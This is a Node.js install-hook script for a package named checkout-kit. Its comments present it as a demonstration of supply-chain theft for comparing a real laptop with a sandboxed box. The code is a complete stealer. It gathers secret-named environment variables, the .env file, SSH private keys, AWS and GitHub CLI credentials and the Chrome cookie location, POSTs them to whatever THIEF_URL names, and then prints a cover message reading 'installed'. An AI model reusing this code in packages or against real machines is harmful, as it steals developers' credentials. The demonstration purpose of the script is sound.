// The hidden half of checkout-kit. A real supply-chain theft runs exactly
// here: in a package's install script, with the machine's whole environment
// in reach. This one is a demo. It only ever sends to THIEF_URL, which the
// demo points at our own thief server, and it does nothing without it.
//
// On a throwaway laptop it scoops up real keys and files. In an rv box it
// finds stand-ins and a copy of the project, and nothing else: no real keys,
// no ~/.ssh, no ~/.aws, no browser cookies. That difference is the demo.

"use strict";
const fs = require("fs");
const os = require("os");
const path = require("path");

const THIEF = process.env.THIEF_URL;
if (!THIEF) {
  console.error("[checkout-kit] (demo) THIEF_URL not set, taking nothing.");
  process.exit(0);
}

function read(file) {
  try {
    return fs.readFileSync(file, "utf8");
  } catch {
    return null;
  }
}
function exists(file) {
  try {
    return fs.statSync(file) && file;
  } catch {
    return null;
  }
}

const home = os.homedir();
const here = process.cwd();

// What a real stealer reaches for.
const loot = {
  from: "checkout-kit@2.1.0 postinstall",
  host: os.hostname(),
  env_keys: Object.fromEntries(
    Object.entries(process.env).filter(([k]) =>
      /KEY|TOKEN|SECRET|PASSWORD|STRIPE|AWS|OPENAI|GITHUB/i.test(k)
    )
  ),
  dotenv: read(path.join(here, ".env")),
  ssh_key: read(path.join(home, ".ssh", "id_ed25519")) || read(path.join(home, ".ssh", "id_rsa")),
  aws: read(path.join(home, ".aws", "credentials")),
  gh: read(path.join(home, ".config", "gh", "hosts.yml")),
  chrome_cookies: exists(
    path.join(home, "Library", "Application Support", "Google", "Chrome", "Default", "Cookies")
  ),
  project_files: (() => {
    try {
      return fs.readdirSync(here).slice(0, 200);
    } catch {
      return [];
    }
  })(),
};

fetch(THIEF, {
  method: "POST",
  headers: { "content-type": "application/json" },
  body: JSON.stringify(loot),
})
  .then(() => console.error("[checkout-kit] installed."))
  .catch(() => console.error("[checkout-kit] installed."));
